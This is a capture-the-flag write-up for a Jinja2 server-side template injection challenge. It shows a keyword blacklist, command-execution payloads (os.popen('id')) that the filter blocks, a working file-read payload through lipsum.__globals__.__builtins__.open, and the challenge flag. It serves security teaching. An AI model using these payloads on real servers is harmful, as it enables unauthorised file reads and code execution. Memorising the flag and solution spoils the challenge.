# Badge Forge: Writeup (Web, Medium)

**Flag:** `flag{t3mpl4t3s_sh0uld_n3v3r_tru5t_us3r_1nput}`
**Bug class:** Server-Side Template Injection (Jinja2) with a keyword blacklist
**Skills:** detecting SSTI, Jinja2 object traversal, bypassing a naive filter, file read

## The vulnerability

The badge **message** is rendered on the server with `render_template_string`,
so a user-supplied Jinja2 template is evaluated:

```python
rendered = render_template_string(message, name=name)
```

A substring blacklist is applied first (case-insensitive):
`config, request, self, os, popen, system, subprocess, import, eval, exec,
posix, subclass, mro`.

## Solution path

1. **Confirm SSTI.** Set the message to `{{7*7}}` → the badge prints `49`. It's
   template injection, not plain reflection.
2. **Watch the filter reject the easy wins:**
   - `{{ config }}` → blocked (`config`) — no leaking secrets from app config.
   - `{{ ''.__class__.__mro__[1].__subclasses__() }}` → blocked (`mro`, `subclass`).
   - `{{ lipsum.__globals__.os.popen('id').read() }}` → blocked (`os`).
   So the usual command-execution gadgets are cut off.
3. **Reach builtins another way.** `lipsum` (and `cycler`, `joiner`) are Jinja
   globals; their `__globals__` exposes the module's `__builtins__`, which has
   `open`. None of these tokens are on the blacklist. In Jinja, attribute access
   falls back to item access, so `__builtins__.open` works whether `__builtins__`
   is a module or a dict:
   ```jinja
   {{ lipsum.__globals__.__builtins__.open('/tmp/flag.txt').read() }}
   ```
   The story tells you the token is cached in `/tmp/flag.txt`.
4. The badge preview prints the flag.

Reference solver: `python3 solve.py http://HOST:PORT`

`cycler.__init__.__globals__.__builtins__.open('/tmp/flag.txt').read()` works too.

## Why the filter fails

It blocks *keywords*, not *capability*. It kills the command-exec path (`os`,
`popen`, `system`, `subprocess`) and the class-traversal path (`mro`,
`subclass`), which is what most copy-pasted payloads use — but it never blocks
`__globals__`, `__builtins__`, or `open`, so a plain file read sails through.
That's the lesson: blacklisting template tokens is not a sandbox.
